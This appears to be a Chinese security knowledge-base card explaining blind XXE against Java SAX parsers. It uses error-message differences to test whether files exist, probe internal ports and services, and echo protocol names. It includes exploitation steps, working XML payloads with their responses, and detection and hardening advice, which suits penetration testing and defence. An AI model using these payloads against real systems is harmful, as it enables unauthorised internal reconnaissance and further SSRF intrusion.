---
id: web-generic-xxe-java-sax-error-message-oracle
title: 盲 XXE 错误消息 oracle：file:// 判文件存在、http:// 探内网端口与服务、错误文本回显协议名（Java SAX 解析器）
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-java-sax-error-message-oracle
tags:
- xxe
- blind-xxe
- error-based
- oracle
- file-existence
- port-scan
- internal-recon
- java
- sax
- ssrf
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1388
  verified_at: '2026-12-19T17:05:47+08:00'
  notes: '已读全文 content.md 与 2 张图核对：file:///etc/passwd → must be well-formed、/etc/passwdxxx → No such file or directory、http://localhost:22/ → Invalid Http response、gopher://localhost/ → unknown protocol: gopher、内网 wiki.company.internal → well-formed、Collaborator 外部实体超时 → The server was not able to produce a timely response、非法 XML → XML version abc not supported，均与原文逐字一致；Java SAX 的判断依据(SAXParseException publicId)一致；未设版本/CVE(原文无)；卡内无来源 URL/文章 ID/比赛名泄漏；dedup 候选 PHP libxml 端口扫描等非同链。'
url: /docs/web/generic/xxe/web-generic-xxe-java-sax-error-message-oracle/
draft: false
kb_aliases:
- Java SAX 盲 XXE 报错 oracle
- XXE 报错判断文件存在
- XXE 错误信息端口探测
- Invalid Http response XXE
- unknown protocol XXE
- 盲 XXE 当盲 SSRF
---

## 一句话结论

当 XXE 不回显实体内容、但错误信息会返回给客户端时，把外部参数实体 `SYSTEM` 分别指向 `file:///路径` 与 `http://主机:端口/`，靠错误文本差异就能做盲探测：`must be well-formed` 表示文件/HTTP 响应已读到，`No such file or directory` 表示文件不存在，`Invalid Http response` 表示端口开放但非 HTTP 服务，`unknown protocol: <协议>` 会回显协议名——盲 XXE 因此可当盲 SSRF 用，枚举文件系统、内网主机与端口服务。

## 原理

- **外部参数实体被引用即解析**：DOCTYPE 内声明的外部参数实体在 `%ext;` 被引用时，解析器立即按其 `SYSTEM` URI 去读取目标；读取失败或内容不合法时抛出解析异常，异常文本若被应用拼进 XML 错误响应，就是攻击者的观测通道。
- **Java SAX 错误文本的差异**（原文依 `org.xml.sax.SAXParseException ... publicId` 判断为 Java SAX 解析器）：
  - `file:///etc/passwd`（存在但不是合法 DTD）→ `The markup declarations contained or pointed to by the document type declaration must be well-formed.`（文件存在且被打开读取）；
  - `file:///etc/passwdxxx`（不存在）→ `... /etc/passwdxxx (No such file or directory)`（错误里还带路径）；
  - `http://localhost:22/`（端口开放但非 HTTP）→ `Invalid Http response`；
  - `gopher://localhost/` → `unknown protocol: gopher`（不支持的协议名被回显）；
  - `http://wiki.company.internal/`（内网主机可达）→ 与“文件存在”相同的 `must be well-formed`（HTTP 响应已读到，只是内容不是合法 DTD）；
  - 外部回连 Collaborator 超时 → `The server was not able to produce a timely response`（可判断出站被阻断）。
- **为什么成立**：解析器不区分内网/外网、不做协议白名单，且把底层异常原文透传给用户；错误类别与目标状态一一对应，就形成无回显实体内容下的布尔/分类 oracle。

## 触发条件

- 存在可注入 XML 的 XXE 点，解析器允许 DOCTYPE 与外部参数实体（Java SAX 默认行为常见）。
- 应用会把解析异常/错误文本返回给客户端（如本例的 `<error>The request is invalid: ...</error>`）。
- 目标可访问待测内网主机/端口，或可触发对攻击者域名的 DNS/HTTP 回连用于验证。
- 探测方需要对这些错误字符串做区分；解析器/应用包装了异常文本时 oracle 失效。

## 利用步骤

1. 探 XML 面：向返回 XML 的端点改发 `POST` + `Content-Type: application/xml` 和一个非法 XML 文档，响应若提示 `XML version "abc" is not supported` 之类即确认走了 XML 解析器。
2. 确认外部实体：`<!ENTITY % ext SYSTEM "http://<collaborator>/x"> %ext;`，看 Collaborator 的 DNS/HTTP 回连或超时报错。
3. 文件存在性：分别提交 `file:///etc/passwd` 与 `file:///etc/passwdxxx` 的外部参数实体，对比 `must be well-formed` 与 `No such file or directory`。
4. 端口/服务探测：把 SYSTEM 换成 `http://localhost:22/`（`Invalid Http response`）、`http://内网主机:端口/` 等，按错误文本判断端口是否开放、是否 HTTP。
5. 协议面：用 `gopher://` 等不常用协议，看 `unknown protocol: <协议名>` 是否回显；按错误差异筛选内网主机与端口，再转入 SSRF 的内网利用手法。

## PoC

```xml
<?xml version="1.0" ?>
<!DOCTYPE root [
<!ENTITY % ext SYSTEM "file:///etc/passwd"> %ext;
]>
<r></r>
```

```text
The markup declarations contained or pointed to by the document type declaration must be well-formed.
```

```xml
<?xml version="1.0" ?>
<!DOCTYPE root [
<!ENTITY % ext SYSTEM "file:///etc/passwdxxx"> %ext;
]>
<r></r>
```

```text
The request is invalid: The request content was malformed:
/etc/passwdxxx (No such file or directory)
```

```xml
<?xml version="1.0" ?>
<!DOCTYPE root [
<!ENTITY % ext SYSTEM "http://localhost:22/"> %ext;
]>
<r></r>
```

```text
The request is invalid: The request content was malformed:
Invalid Http response
```

```xml
<?xml version="1.0" ?>
<!DOCTYPE root [ <!ENTITY % ext SYSTEM "gopher://localhost/"> %ext; ]>
<r></r>
```

```text
The request is invalid: The request content was malformed:
unknown protocol: gopher
```

## 变体与关联

- 同题材不同解析器：PHP libxml/simplexml 用 `Connection refused` 等错误差异扫端口，见 [[web-generic-xxe-external-entity-internal-port-scan]]；本卡是 Java SAX 错误文本（`Invalid Http response`/`unknown protocol`/`must be well-formed`）并扩展了 `file://` 文件存在性 oracle。
- 把“错误消息”从探测升级为内容外带（文件内容拼进实体 SYSTEM 标识符触发 `no protocol`/`unknown protocol` 报错回显整份文件），见 [[web-generic-xxe-system-id-protocol-error-file-exfil]]。
- 出站被防火墙阻断时，借内网 SSRF 端点代取外部 DTD 恢复外部实体能力，见 [[web-generic-xxe-no-egress-internal-ssrf-dtd-proxy]]。
- 与普通盲 SSRF 的 canary/侧信道方法可互参：此处用解析错误文本充当状态码/响应差异。

## 检测与防御

- 禁用 DOCTYPE 与外部实体（Java：`disallow-doctype-decl=true`、`external-general-entities=false`、`external-parameter-entities=false`）；从根本上消除 oracle。
- 错误处理：不要把解析异常原文返回给客户端，统一错误页/通用错误码；异常细节只写服务端日志。
- 网络：限制服务端可访问内网范围与出站；探测/连接失败也会留下防火墙与连接日志。
- 检测：请求体出现 `<!DOCTYPE`、`<!ENTITY %`、`SYSTEM "file://`、`SYSTEM "http://127.0.0.1` / 内网 IP；响应错误文本含 `unknown protocol`、`Invalid Http response`、`No such file or directory` 等解析器特征。
